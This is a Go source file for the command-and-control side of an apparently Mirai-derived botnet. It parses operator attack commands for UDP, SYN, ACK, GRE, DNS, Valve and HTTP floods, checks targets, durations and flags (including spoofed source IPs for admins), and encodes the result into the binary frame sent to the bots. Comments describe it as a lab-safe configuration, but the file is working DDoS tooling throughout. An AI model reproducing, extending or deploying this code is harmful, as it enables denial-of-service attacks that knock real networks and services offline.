package main

import (
	"encoding/binary"
	"errors"
	"fmt"
	"net"
	"sort"
	"strconv"
	"strings"

	"github.com/mattn/go-shellwords"
)

type AttackInfo struct {
	attackID          uint8
	attackFlags       []uint8
	attackDescription string
}

type Attack struct {
	Duration uint32
	Type     uint8
	Targets  map[uint32]uint8 // Prefix/netmask
	Flags    map[uint8]string // key=value
}

type FlagInfo struct {
	flagID          uint8
	flagDescription string
}

// AttackLimits carries the operator-configurable validation bounds. The
// defaults mirror the lab-safe CNC configuration (300 second attacks, 1024
// byte commands, 255 targets/flag bytes).
type AttackLimits struct {
	MaxDuration     uint32
	MaxBots         int
	MaxTargets      int
	MaxCommandBytes int
	MaxFlagValueLen int
}

func DefaultAttackLimits() AttackLimits {
	return AttackLimits{
		MaxDuration:     defaultMaxAttackDur,
		MaxBots:         defaultMaxBots,
		MaxTargets:      255,
		MaxCommandBytes: maxLineLen,
		MaxFlagValueLen: 255,
	}
}

var flagInfoLookup = map[string]FlagInfo{
	"len":      {0, "Size of packet data, default is 512 bytes"},
	"rand":     {1, "Randomize packet data content, default is 1 (yes)"},
	"tos":      {2, "TOS field value in IP header, default is 0"},
	"ident":    {3, "ID field value in IP header, default is random"},
	"ttl":      {4, "TTL field in IP header, default is 255"},
	"df":       {5, "Set the Dont-Fragment bit in IP header, default is 0 (no)"},
	"sport":    {6, "Source port, default is random"},
	"dport":    {7, "Destination port, default is random"},
	"domain":   {8, "Domain name to attack"},
	"dhid":     {9, "Domain name transaction ID, default is random"},
	"urg":      {11, "Set the URG bit in IP header, default is 0 (no)"},
	"ack":      {12, "Set the ACK bit in IP header, default is 0 (no) except for ACK flood"},
	"psh":      {13, "Set the PSH bit in IP header, default is 0 (no)"},
	"rst":      {14, "Set the RST bit in IP header, default is 0 (no)"},
	"syn":      {15, "Set the SYN bit in IP header, default is 0 (no) except for SYN flood"},
	"fin":      {16, "Set the FIN bit in IP header, default is 0 (no)"},
	"seqnum":   {17, "Sequence number value in TCP header, default is random"},
	"acknum":   {18, "Ack number value in TCP header, default is random"},
	"gcip":     {19, "Set internal IP to destination ip, default is 0 (no)"},
	"method":   {20, "HTTP method name, default is get"},
	"postdata": {21, "POST data, default is empty/none"},
	"path":     {22, "HTTP path, default is /"},
	"conns":    {24, "Number of connections"},
	"source":   {25, "Source IP address, 255.255.255.255 for random"},
}

var attackInfoLookup = map[string]AttackInfo{
	"udp":      {0, []uint8{2, 3, 4, 0, 1, 5, 6, 7, 25}, "UDP flood"},
	"vse":      {1, []uint8{2, 3, 4, 5, 6, 7}, "Valve source engine specific flood"},
	"dns":      {2, []uint8{2, 3, 4, 5, 6, 7, 8, 9}, "DNS resolver flood using the targets domain, input IP is ignored"},
	"syn":      {3, []uint8{2, 3, 4, 5, 6, 7, 11, 12, 13, 14, 15, 16, 17, 18, 25}, "SYN flood"},
	"ack":      {4, []uint8{0, 1, 2, 3, 4, 5, 6, 7, 11, 12, 13, 14, 15, 16, 17, 18, 25}, "ACK flood"},
	"stomp":    {5, []uint8{0, 1, 2, 3, 4, 5, 7, 11, 12, 13, 14, 15, 16}, "TCP stomp flood"},
	"greip":    {6, []uint8{0, 1, 2, 3, 4, 5, 6, 7, 19, 25}, "GRE IP flood"},
	"greeth":   {7, []uint8{0, 1, 2, 3, 4, 5, 6, 7, 19, 25}, "GRE Ethernet flood"},
	"udpplain": {9, []uint8{0, 1, 7}, "UDP flood with less options. optimized for higher PPS"},
	"http":     {10, []uint8{8, 7, 20, 21, 22, 24}, "HTTP flood"},
}

type flagKind uint8

const (
	flagString flagKind = iota
	flagBool
	flagByte
	flagUint16
	flagUint32
	flagConns
	flagPort
	flagIPv4
)

// flagKinds maps each wire flag ID to the validation performed on its value.
var flagKinds = map[uint8]flagKind{
	0:  flagUint16, // len
	1:  flagBool,   // rand
	2:  flagByte,   // tos
	3:  flagUint16, // ident
	4:  flagByte,   // ttl
	5:  flagBool,   // df
	6:  flagPort,   // sport
	7:  flagPort,   // dport
	8:  flagString, // domain
	9:  flagUint16, // dhid
	11: flagBool,   // urg
	12: flagBool,   // ack
	13: flagBool,   // psh
	14: flagBool,   // rst
	15: flagBool,   // syn
	16: flagBool,   // fin
	17: flagUint32, // seqnum
	18: flagUint32, // acknum
	19: flagBool,   // gcip
	20: flagString, // method
	21: flagString, // postdata
	22: flagString, // path
	24: flagConns,  // conns
	25: flagIPv4,   // source
}

func uint8InSlice(a uint8, list []uint8) bool {
	for _, b := range list {
		if b == a {
			return true
		}
	}
	return false
}

func attackInfoByID(id uint8) (AttackInfo, bool) {
	for _, info := range attackInfoLookup {
		if info.attackID == id {
			return info, true
		}
	}
	return AttackInfo{}, false
}

// NewAttack parses an attack command with the default lab limits.
func NewAttack(str string, admin int) (*Attack, error) {
	return NewAttackWithLimits(str, admin, DefaultAttackLimits())
}

// NewAttackWithLimits parses and validates an attack command of the form
//
//	<type> <targets> <duration> [flag=value ...]
//
// All numeric flags, ranges, flag names per attack type, target prefixes and
// duration caps are validated here so malformed commands never reach a bot.
func NewAttackWithLimits(str string, admin int, limits AttackLimits) (*Attack, error) {
	if limits.MaxDuration == 0 || limits.MaxDuration > 3600 {
		limits.MaxDuration = defaultMaxAttackDur
	}
	if limits.MaxTargets <= 0 || limits.MaxTargets > 255 {
		limits.MaxTargets = 255
	}
	if limits.MaxFlagValueLen <= 0 || limits.MaxFlagValueLen > 255 {
		limits.MaxFlagValueLen = 255
	}
	if limits.MaxCommandBytes > 0 && len(str) > limits.MaxCommandBytes {
		return nil, fmt.Errorf("Attack command is too long (max %d bytes)", limits.MaxCommandBytes)
	}

	args, err := shellwords.Parse(str)
	if err != nil {
		return nil, fmt.Errorf("Invalid attack command: %v", err)
	}
	atk := &Attack{Targets: make(map[uint32]uint8), Flags: make(map[uint8]string)}

	// Parse attack name.
	if len(args) == 0 {
		return nil, errors.New("Must specify an attack name")
	}
	if args[0] == "?" {
		var validCmdList strings.Builder
		validCmdList.WriteString("\033[37;1mAvailable attack list\r\n\033[36;1m")
		names := make([]string, 0, len(attackInfoLookup))
		for cmdName := range attackInfoLookup {
			names = append(names, cmdName)
		}
		sort.Strings(names)
		for _, cmdName := range names {
			validCmdList.WriteString(cmdName + ": " + attackInfoLookup[cmdName].attackDescription + "\r\n")
		}
		return nil, errors.New(validCmdList.String())
	}
	atkInfo, exists := attackInfoLookup[args[0]]
	if !exists {
		return nil, fmt.Errorf("\033[33;1m%s \033[31mis not a valid attack!", args[0])
	}
	atk.Type = atkInfo.attackID
	args = args[1:]

	// Parse targets.
	if len(args) == 0 {
		return nil, errors.New("Must specify prefix/netmask as targets")
	}
	if args[0] == "?" {
		return nil, errors.New("\033[37;1mComma delimited list of target prefixes\r\nEx: 192.168.0.1\r\nEx: 10.0.0.0/8\r\nEx: 8.8.8.8,127.0.0.0/29")
	}
	targets, err := parseTargetList(args[0], limits.MaxTargets)
	if err != nil {
		return nil, err
	}
	atk.Targets = targets
	args = args[1:]

	// Parse attack duration.
	if len(args) == 0 {
		return nil, errors.New("Must specify an attack duration")
	}
	if args[0] == "?" {
		return nil, errors.New("\033[37;1mDuration of the attack, in seconds")
	}
	duration, err := parseUintRange(args[0], 1, uint64(limits.MaxDuration))
	if err != nil {
		return nil, fmt.Errorf("Invalid attack duration, near %s. Duration must be between 1 and %d seconds", args[0], limits.MaxDuration)
	}
	atk.Duration = uint32(duration)
	args = args[1:]

	// Parse flags.
	for len(args) > 0 {
		if args[0] == "?" {
			var validFlags strings.Builder
			validFlags.WriteString("\033[37;1mList of flags key=val seperated by spaces. Valid flags for this method are\r\n\r\n")
			for _, flagID := range atkInfo.attackFlags {
				for flagName, flagInfo := range flagInfoLookup {
					if flagID == flagInfo.flagID {
						validFlags.WriteString(flagName + ": " + flagInfo.flagDescription + "\r\n")
						break
					}
				}
			}
			validFlags.WriteString("\r\nValue of 65535 for a flag denotes random (for ports, etc)\r\n")
			validFlags.WriteString("Ex: seq=0\r\nEx: sport=0 dport=65535")
			return nil, errors.New(validFlags.String())
		}
		flagSplit := strings.SplitN(args[0], "=", 2)
		if len(flagSplit) != 2 || flagSplit[0] == "" {
			return nil, fmt.Errorf("Invalid key=value flag combination near %s", args[0])
		}
		flagName, flagValue := flagSplit[0], flagSplit[1]
		flagInfo, exists := flagInfoLookup[flagName]
		if !exists || !uint8InSlice(flagInfo.flagID, atkInfo.attackFlags) || (admin == 0 && flagInfo.flagID == 25) {
			return nil, fmt.Errorf("Invalid flag key %s, near %s", flagName, args[0])
		}
		if _, duplicate := atk.Flags[flagInfo.flagID]; duplicate {
			return nil, fmt.Errorf("Duplicate flag key %s", flagName)
		}
		normalized, err := normalizeAndValidateFlagValue(flagInfo.flagID, flagValue, limits.MaxFlagValueLen)
		if err != nil {
			return nil, fmt.Errorf("Invalid value for flag %s: %v", flagName, err)
		}
		atk.Flags[flagInfo.flagID] = normalized
		args = args[1:]
	}

	return atk, nil
}

// parseTargetList parses a comma-separated list of IPv4 addresses/prefixes.
// Only IPv4 is accepted because the bot protocol encodes targets as a 32-bit
// address plus an 8-bit mask.
func parseTargetList(raw string, maxTargets int) (map[uint32]uint8, error) {
	if raw == "" {
		return nil, errors.New("Blank target specified!")
	}
	if maxTargets <= 0 || maxTargets > 255 {
		maxTargets = 255
	}
	cidrArgs := strings.Split(raw, ",")
	if len(cidrArgs) > maxTargets {
		return nil, fmt.Errorf("Cannot specify more than %d targets in a single attack!", maxTargets)
	}
	targets := make(map[uint32]uint8, len(cidrArgs))
	for _, cidr := range cidrArgs {
		cidr = strings.TrimSpace(cidr)
		if cidr == "" {
			return nil, errors.New("Blank target specified!")
		}
		cidrInfo := strings.Split(cidr, "/")
		if len(cidrInfo) > 2 {
			return nil, fmt.Errorf("Too many /'s in prefix, near %s", cidr)
		}
		prefix := cidrInfo[0]
		netmask := uint8(32)
		if len(cidrInfo) == 2 {
			mask, err := strconv.Atoi(cidrInfo[1])
			if err != nil || mask < 0 || mask > 32 {
				return nil, fmt.Errorf("Invalid netmask was supplied, near %s", cidr)
			}
			netmask = uint8(mask)
		}
		ip := net.ParseIP(prefix)
		if ip == nil {
			return nil, fmt.Errorf("Failed to parse IP address, near %s", cidr)
		}
		v4 := ip.To4()
		if v4 == nil {
			return nil, fmt.Errorf("Only IPv4 targets are supported, near %s", cidr)
		}
		targets[binary.BigEndian.Uint32(v4)] = netmask
	}
	return targets, nil
}

// parseUintRange parses a plain unsigned decimal integer (no sign, no spaces)
// and enforces min <= value <= max.
func parseUintRange(s string, min, max uint64) (uint64, error) {
	if s == "" {
		return 0, errors.New("empty numeric value")
	}
	for i := 0; i < len(s); i++ {
		if s[i] < '0' || s[i] > '9' {
			return 0, errors.New("value must be an unsigned decimal integer")
		}
	}
	v, err := strconv.ParseUint(s, 10, 64)
	if err != nil {
		return 0, errors.New("value is out of range")
	}
	if v < min || v > max {
		return 0, fmt.Errorf("value must be between %d and %d", min, max)
	}
	return v, nil
}

// normalizeAndValidateFlagValue validates a flag value according to its wire
// ID and returns the normalized form ("true"/"false" become "1"/"0").
func normalizeAndValidateFlagValue(flagID uint8, value string, maxLen int) (string, error) {
	if maxLen <= 0 || maxLen > 255 {
		maxLen = 255
	}
	if value == "" {
		return "", errors.New("value must not be empty")
	}
	if len(value) > maxLen {
		return "", fmt.Errorf("value must not exceed %d bytes", maxLen)
	}
	switch flagKinds[flagID] {
	case flagBool:
		v := strings.ToLower(value)
		switch v {
		case "true":
			v = "1"
		case "false":
			v = "0"
		}
		if v != "0" && v != "1" {
			return "", errors.New("value must be 0 or 1")
		}
		return v, nil
	case flagByte:
		if _, err := parseUintRange(value, 0, 255); err != nil {
			return "", err
		}
	case flagUint16:
		if _, err := parseUintRange(value, 0, 65535); err != nil {
			return "", err
		}
	case flagPort:
		if _, err := parseUintRange(value, 0, 65535); err != nil {
			return "", err
		}
	case flagUint32:
		if _, err := parseUintRange(value, 0, 4294967295); err != nil {
			return "", err
		}
	case flagConns:
		if _, err := parseUintRange(value, 1, 1024); err != nil {
			return "", errors.New("conns must be between 1 and 1024")
		}
	case flagIPv4:
		ip := net.ParseIP(value)
		if ip == nil || ip.To4() == nil {
			return "", errors.New("value must be an IPv4 address")
		}
	case flagString:
		switch flagID {
		case 8: // domain
			if !isValidDomain(value) {
				return "", errors.New("domain must contain only letters, digits, dots, hyphens and underscores")
			}
		case 20: // HTTP method
			if !isHTTPToken(value) {
				return "", errors.New("method must be a valid HTTP token of at most 16 characters")
			}
		case 21: // POST data
			if containsControlChars(value) {
				return "", errors.New("postdata must not contain control characters")
			}
		case 22: // HTTP path
			if !strings.HasPrefix(value, "/") {
				return "", errors.New("path must start with /")
			}
			if containsControlChars(value) || strings.ContainsAny(value, " \t") {
				return "", errors.New("path must not contain whitespace or control characters")
			}
		}
	}
	return value, nil
}

func containsControlChars(s string) bool {
	for i := 0; i < len(s); i++ {
		if s[i] < 0x20 || s[i] == 0x7f {
			return true
		}
	}
	return false
}

func isValidDomain(s string) bool {
	if s == "" || len(s) > 255 {
		return false
	}
	s = strings.TrimSuffix(s, ".")
	if s == "" {
		return false
	}
	for _, label := range strings.Split(s, ".") {
		if len(label) == 0 || len(label) > 63 {
			return false
		}
		for i := 0; i < len(label); i++ {
			c := label[i]
			if (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '-' || c == '_' {
				continue
			}
			return false
		}
	}
	return true
}

func isHTTPToken(s string) bool {
	if s == "" || len(s) > 16 {
		return false
	}
	const separators = "!#$%&'*+-.^_`|~"
	for i := 0; i < len(s); i++ {
		c := s[i]
		if (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') {
			continue
		}
		if strings.IndexByte(separators, c) >= 0 {
			continue
		}
		return false
	}
	return true
}

// Build encodes the attack into the wire frame expected by the bot:
//
//	uint16 totalLen | uint32 duration | uint8 type | uint8 targetCount |
//	targetCount * (uint32 prefix | uint8 netmask) | uint8 flagCount |
//	flagCount * (uint8 flagID | uint8 valueLen | value...)
//
// Targets and flags are sorted so the same attack always produces the same
// bytes, which makes the encoder testable.
func (a *Attack) Build() ([]byte, error) {
	if a == nil {
		return nil, errors.New("nil attack")
	}
	if a.Duration == 0 || a.Duration > 3600 {
		return nil, fmt.Errorf("Invalid attack duration: %d", a.Duration)
	}
	atkInfo, ok := attackInfoByID(a.Type)
	if !ok {
		return nil, fmt.Errorf("Invalid attack type: %d", a.Type)
	}
	if len(a.Targets) == 0 {
		return nil, errors.New("Must specify at least one target")
	}
	if len(a.Targets) > 255 {
		return nil, errors.New("Cannot specify more than 255 targets in a single attack!")
	}
	if len(a.Flags) > 255 {
		return nil, errors.New("Cannot have more than 255 flags")
	}

	type targetEntry struct {
		addr uint32
		bits uint8
	}
	targets := make([]targetEntry, 0, len(a.Targets))
	for addr, bits := range a.Targets {
		if bits > 32 {
			return nil, fmt.Errorf("Invalid netmask: %d", bits)
		}
		targets = append(targets, targetEntry{addr: addr, bits: bits})
	}
	sort.Slice(targets, func(i, j int) bool {
		if targets[i].addr != targets[j].addr {
			return targets[i].addr < targets[j].addr
		}
		return targets[i].bits < targets[j].bits
	})

	type flagEntry struct {
		id  uint8
		val string
	}
	flags := make([]flagEntry, 0, len(a.Flags))
	for id, value := range a.Flags {
		if !uint8InSlice(id, atkInfo.attackFlags) {
			return nil, fmt.Errorf("Flag %d is not valid for attack type %d", id, a.Type)
		}
		normalized, err := normalizeAndValidateFlagValue(id, value, 255)
		if err != nil {
			return nil, fmt.Errorf("Invalid value for flag %d: %v", id, err)
		}
		flags = append(flags, flagEntry{id: id, val: normalized})
	}
	sort.Slice(flags, func(i, j int) bool { return flags[i].id < flags[j].id })

	buf := make([]byte, 0, 64)
	var tmp4 [4]byte
	binary.BigEndian.PutUint32(tmp4[:], a.Duration)
	buf = append(buf, tmp4[:]...)
	buf = append(buf, a.Type, byte(len(targets)))
	for _, t := range targets {
		binary.BigEndian.PutUint32(tmp4[:], t.addr)
		buf = append(buf, tmp4[:]...)
		buf = append(buf, t.bits)
	}
	buf = append(buf, byte(len(flags)))
	for _, f := range flags {
		if len(f.val) > 255 {
			return nil, errors.New("Flag value cannot be more than 255 bytes!")
		}
		buf = append(buf, f.id, byte(len(f.val)))
		buf = append(buf, f.val...)
	}
	if len(buf) > 4096 {
		return nil, errors.New("Max buffer is 4096")
	}
	out := make([]byte, 2, 2+len(buf))
	binary.BigEndian.PutUint16(out, uint16(len(buf)+2))
	out = append(out, buf...)
	return out, nil
}
